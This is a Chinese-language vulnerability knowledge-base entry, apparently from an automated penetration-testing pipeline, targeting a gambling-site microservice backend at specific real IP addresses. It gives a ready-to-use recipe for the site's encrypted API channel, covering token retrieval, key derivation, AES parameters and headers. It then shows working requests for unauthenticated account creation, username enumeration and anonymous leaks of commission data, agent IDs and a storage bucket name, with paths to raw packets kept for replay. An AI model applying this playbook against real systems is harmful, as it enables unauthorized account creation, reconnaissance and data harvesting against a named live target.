## 适用面
同族博彩站群 Go 微服务（/hall/api/*，agent-server / member-center-v2 / risk-server / active-server-v2 / finance-center），chipher 信道。
本条目标：https://143.20.213.178（siteCode 1382 / CNY），主站 153.43.181.9:5001（同后端）。
同族同端点参考：kb#534（siteCode 1565，createAccountV2 落库自证 + accountType 权限门 + username 注入阴性）、kb#532（同站 extract 资金出口 + 证据纪律）；通道配方源头 kb#517（siteCode 526）。
**本条差异**：独立站点实例 siteCode 1382；新增 commissionMarquee 匿名佣金明细、userAgentMode 泄露 agent_id、getCreateAccountConfig / getPublicityV3 配置与 OSS bucket 名、siteCode=9999 网关对照、finance 侧 41050/41080/41040 边界。

## 前置条件
- 能访问目标 api_domain（无需任何账号/凭据）
- python3 + pycryptodome + requests（或 curl）；**直连目标（trust_env=False / --noproxy '*'），不走平台流量代理**
- 匿名 POST /hall/api/gohal/getSysInfo 取 data.token（该站静态固定，可复用）

## 通道配方（照抄即用）
1. 取游客 token：
   POST /hall/api/gohal/getSysInfo?now=<ms>&os_type=1
   头：Content-Type: application/json;charset=UTF-8 / x-data-mode: plain / siteCode: 1382 / platformType: 5 / domain: 153.43.181.9:5001 / currency: CNY
   body：{}
   → 200 / 8550B {"code":1,"msg":"返回成功","data":{"token":"<游客token>","registermode":3,"register_validate_mode":6,...}}
2. key = md5(token + md5(token).hexdigest()).hexdigest()[2:18]（16 字节 hex 串直接当 key）
3. 加密：AES-128-CBC / PKCS7 填充 / IV=5421698523412578，密文取**裸 base64**
   body = {"encryptString": "<base64(...)>"}
4. 请求头（头族）：x-data-mode: json_cipher + siteCode: 1382 / platformType: 5 / domain: 153.43.181.9:5001 / currency: CNY / language: zh / x-version: v7.6.7 / devicetype: PC_Windows
   + x-object-id: {"uid":"","browserLanguage":"zh-CN","init":{"device":"a1b2c3d4e5f60718","created":<ms>,"version":"v7.6.7"}} + x-request-id: <uuid> + timestamp: <ms>
5. **token 头完全删除**（不填任何值；填随机假值会撞网关 410099「当前设备已被登出」）

## 复现步骤与判据

### ① 零凭据真实开户 + 落库自证（三次独立复现）
新随机名 7sinh57s7h0y 首次：
POST /hall/api/agent/promote/createAccountV2   body=enc({"username":"7sinh57s7h0y","password":"<测试口令>","userType":1})
→ HTTP/2 200 / 149B
   x-env-go-biz-agent-server: 0
   x-env-go-biz-member-center-v2: 0
   x-env-go-biz-risk-server: 0
   x-env-go-biz-active-server-v2: 0
   密文解 → {"code":1,"msg":"返回成功","time":...,"data":{"username":"","password":""}}

1.5s 后同名重放（同一密文体）：
→ HTTP/2 200 / 98B   x-saas-server-id: f586544bf-ggtv5
   {"errorCode":41061038,"code":1038,"msg":"会员账号已存在，不能开户","time":...}
⇒ 首次真实写库（若未落库，重放应仍 code:1）

二次/三次独立复现：
- bazevtuko6wr：create → 200/149B code:1；1.2s 重放 → 200/98B code:1038
- 01xa6ymqfxx7：create → 200/149B code:1

### ② 零凭据账号枚举面（code:1 / 1038 二分判存在性）
- username="test"  → 200/98B {"errorCode":41061038,"code":1038,"msg":"会员账号已存在，不能开户"}（x-saas-server-id f586544bf-bzsnc）
- username="admin" → 200/98B 同上 1038（x-saas-server-id f586544bf-6w2cz）
- username="test2" → 200/149B 解 {"code":1,"msg":"返回成功"}（不存在，受理）
- username="sbas4219ad" → 200/149B 解 {"code":1,"msg":"返回成功"}（不存在，受理）
⇒ 二值分叉稳定，可零凭据批量判定任意用户名是否已注册

### ③ accountType 权限门被后端真实消费（三档分离）
- accountType=15（会员）→ 200/149B 解 {"code":1,"msg":"返回成功"}（x-env-go-biz-active-server-v2:0）
- accountType=16（专业代理）→ 200/89B {"errorCode":41060,"code":0,"msg":"没有此类型账号开户权限"}
- accountType=1 / 2 → 200/68B {"errorCode":41060,"code":0,"msg":"参数异常"}
⇒ 证明 handler 真实执行权限分支；零凭据只能开会员档

### ④ 同命名空间匿名信息泄露（同一 fail-open 面扩展）
- POST /hall/api/agent/promote/commissionMarquee  body=enc({})
  → 200/1281B 解 {"code":1,"data":[{"userIdx":"41****370","commission":887.16,"agentLevel":3},{"userIdx":"20****424","commission":637.69,"agentLevel":5},{"userIdx":"32****631","commission":447.77,"agentLevel":6},...]}
  匿名可读他人佣金金额与代理等级；?p=344 / ?page=1 / ?userIdx=41 均无影响，固定返回同批
- POST userAgentMode  body=enc({}) → 200/257B 解 {"code":1,"data":{"agent_id":10003,"agentModeName":"全民代理","settleDuration":1,...}}（泄露真实业务 ID）
- GET getCreateAccountConfig → 200/320B 解 {"code":1,"data":{"batchCreateDirect":"2","batchCreateMember":"2","batchCreateAgent":"2","registerValidateMode":6,"register_action_check":0,...}}
- GET getPublicityV3 → 200/364B 解 {"code":1,"data":{"jointImage":"https://<bucket>-1382-ppp.oss-accelerate.aliyuncs.com/siteadmin/agent/img/a..."}}（泄露站点自有 OSS bucket 名）
- POST agentBasic  body=enc({}) → 200/257B 解 {"code":1,"data":{"parentUserIdx":0,"parentUsername":"","promoteLevelId":0,"isProAgent":false,...}}

### ⑤ 阴性对照三条（排除统一拦截层伪造 200）
- A：POST /hall/api/agent/promote/qaRndAct9x2（不存在的 action）→ 404 / 9B "Not Found"，**无任何 x-env-go-biz 响应头**（真实端点均带 x-env-go-biz-*:0 ⇒ 业务层与拦截层分离）
- B：64 字节非合法 AES 密文（或裸 64 字节 A 串）→ 200/97B {"errorCode":41060,"code":0,"msg":"解析包异常(error : 5e819fb51d95f2da)"}（专属解密失败档位，与正常 DTO 分叉分离）
- C：siteCode 改 9999 → 200/125B {"msg":"Failed to obtain server, please try again(...)","code":0,"err_code":41000}（网关未路由档位，证明 41000≠业务码，排除缓存/CDN 兜底）

### ⑥ 影响边界（不夸大）
- 资金「写」仍不可达：cashV3 → 41050「试玩账号无权限」、takeoutGold → 41080、rechargeFund/receive → 41040。网关在 token 缺失时注入"试玩账号"身份并以账号类型门兜底 finance 侧。
- 开户得到的会员账号无法登录：member/login 全契约（loginType 1/2/4 + 完整 userLoginBasePayload + version=9 + session_key）恒返 41002006「参数异常」，未进入口令校验层 ⇒「开户→正式身份→资金写」链路未贯通。
- 因此定性为「认证层系统性缺失 + 零凭据真实开户/账号枚举 + 同命名空间匿名信息泄露」，**不是**「资金已被绕过」。

## 证伪条件
1) 同一新名首次 POST 后 1s 重放不出现 1038（恒 code:1）→ 落库自证失效，核心结论推翻；
2) test/admin 不落 1038 而落 code:1 → 枚举面不成立；
3) accountType=16 改为 code:1 放行 → 权限门结论失效。
以上三条在本轮三次独立执行中均未触发。

## 失败时的常见原因
- key 派生错：必须是 md5(token+md5(token).hexdigest()).hexdigest()[2:18]，不是 md5(token) 或其它区间；
- token 头填了随机假值 → 网关 410099「当前设备已被登出」；正确做法是**完全删除**该头；
- 明文 JSON 体（未走 chipher）→ 200/97B「解析包异常」；
- 头族不齐（缺 siteCode / x-version / domain / x-object-id）→ 退化「参数异常」；
- 把「空体/解密失败也 code:1」当成功 → 误报。**证据纪律：只采信 DTO 分叉档位（1038 vs code:1 vs 参数异常），首打 code:1 单独不构成证据。**

## 原始报文落盘
/root/artex/data/tasks/151/i23016/p1（S1_* 信道定标、S2_* 新名/test/admin、S3_* 重放、N1/N2/N3 阴性对照）
/root/artex/data/tasks/151/i23016/p2（cfg、at15/at16、D 组 create→replay）
/root/artex/data/tasks/151/i23016/p3（24 action × GET/POST 匿名挂载矩阵、参数差分）
/root/artex/data/tasks/151/i23016/p4（枚举 probe、login 契约差分）
每条含 .body 原始响应与 .hdr 响应头，可逐发重放。